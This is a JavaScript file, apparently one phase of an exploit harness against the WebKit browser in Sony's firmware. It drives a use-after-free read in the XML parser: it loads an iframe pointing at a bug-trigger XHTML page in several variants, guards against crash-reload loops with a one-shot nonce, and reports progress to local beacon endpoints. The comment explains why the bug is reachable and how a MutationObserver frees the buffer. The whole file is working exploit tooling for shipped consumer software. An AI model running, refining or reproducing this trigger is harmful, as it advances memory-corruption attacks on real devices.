/*
 * Phase 07 — XMLDocumentParser libxml2 input-buffer UAF read.
 *
 * Upstream fix f4d7b99959 is absent from Sony's WebKit-1400 source:
 * XMLDocumentParser::startElementNs() drains the microtask queue for a custom
 * element BEFORE copying libxml2's borrowed attribute spans. A MutationObserver
 * microtask removes the hosted XHTML iframe, which stops the parser and frees
 * libxml2's input buffer, and the resumed frame then copies bytes from the
 * freed buffer into the element's attributes (toAtomString).
 *
 * One-shot guard prevents the guide's crash-reload loop from exhausting RAM.
 */
(function () {
  'use strict';
  function b(tag, data) {
    window.recon_beacon('/beacon/' + tag, data);
  }
  function sb(tag, data) {
    var url =
      '/beacon/' +
      tag +
      '?run=' +
      encodeURIComponent(window.RC.run || 'local') +
      '&seq=1001&phase=' +
      encodeURIComponent(window.RC.phase || '07_xmlprobe') +
      '&variant=' +
      encodeURIComponent(window.RC.variant || 'exact');
    try {
      var xhr = new XMLHttpRequest();
      xhr.open('POST', url, false);
      xhr.send(String(data));
    } catch (error) {
      b(tag, data);
    }
  }
  function oneshot(tag) {
    var nonce = String(window.RC.nonce || 'none');
    var key = 'rc_oneshot_' + tag;
    var seen = '';
    try {
      seen = localStorage.getItem(key) || '';
    } catch (e) {}
    if (!seen) {
      try {
        var match = new RegExp('(?:^|; )' + key + '=([^;]+)').exec(document.cookie || '');
        if (match) seen = decodeURIComponent(match[1]);
      } catch (e2) {}
    }
    if (seen === nonce) return false;
    try {
      localStorage.setItem(key, nonce);
    } catch (e3) {}
    try {
      document.cookie = key + '=' + encodeURIComponent(nonce) + '; path=/; max-age=300';
    } catch (e4) {}
    return true;
  }

  b('PHASE_START', 'phase=07_xmlprobe|variant=' + window.RC.variant);
  if (!oneshot('07_xmlprobe')) {
    sb('XMLPROBE_SKIP', 'oneshot|nonce=' + String(window.RC.nonce || 'none'));
    window.settle('RECON_XMLPROBE_SKIPPED', true);
    return;
  }
  setTimeout(function () {
    window.settle('RECON_XMLPROBE_DONE', true);
  }, 15000);

  var parentSeq = 0;
  window.__xmlAfterRemove = function (data) {
    parentSeq++;
    var url =
      '/beacon/XML_MO_REMOVED?run=' +
      encodeURIComponent(window.RC.run || 'local') +
      '&seq=' +
      (2000 + parentSeq) +
      '&phase=' +
      encodeURIComponent(window.RC.phase || '07_xmlprobe') +
      '&variant=' +
      encodeURIComponent(window.RC.variant || 'exact');
    try {
      var x = new XMLHttpRequest();
      x.open('POST', url, false);
      x.send(String(data));
    } catch (e) {
      b('XML_MO_REMOVED', data);
    }
  };

  var variant = window.RC.variant || 'exact';
  var noattr = variant === 'noattr' || variant === 'noattrremove';
  var mode = variant === 'remove' || variant === 'noattrremove' ? 'remove' : 'stop';
  var frame = document.createElement('iframe');
  frame.id = 'frame';
  frame.width = 300;
  frame.height = 150;
  frame.src =
    '/phases/' + (noattr ? 'xmlbug-noattr.xhtml' : 'xmlbug.xhtml') + '?mode=' + mode + '&t=' + Date.now();
  document.body.appendChild(frame);
  b(
    'XMLPROBE_IFRAME',
    'src=' +
      encodeURIComponent(frame.src) +
      '|variant=' +
      variant +
      '|noattr=' +
      (noattr ? 1 : 0) +
      '|mode=' +
      mode,
  );
})();
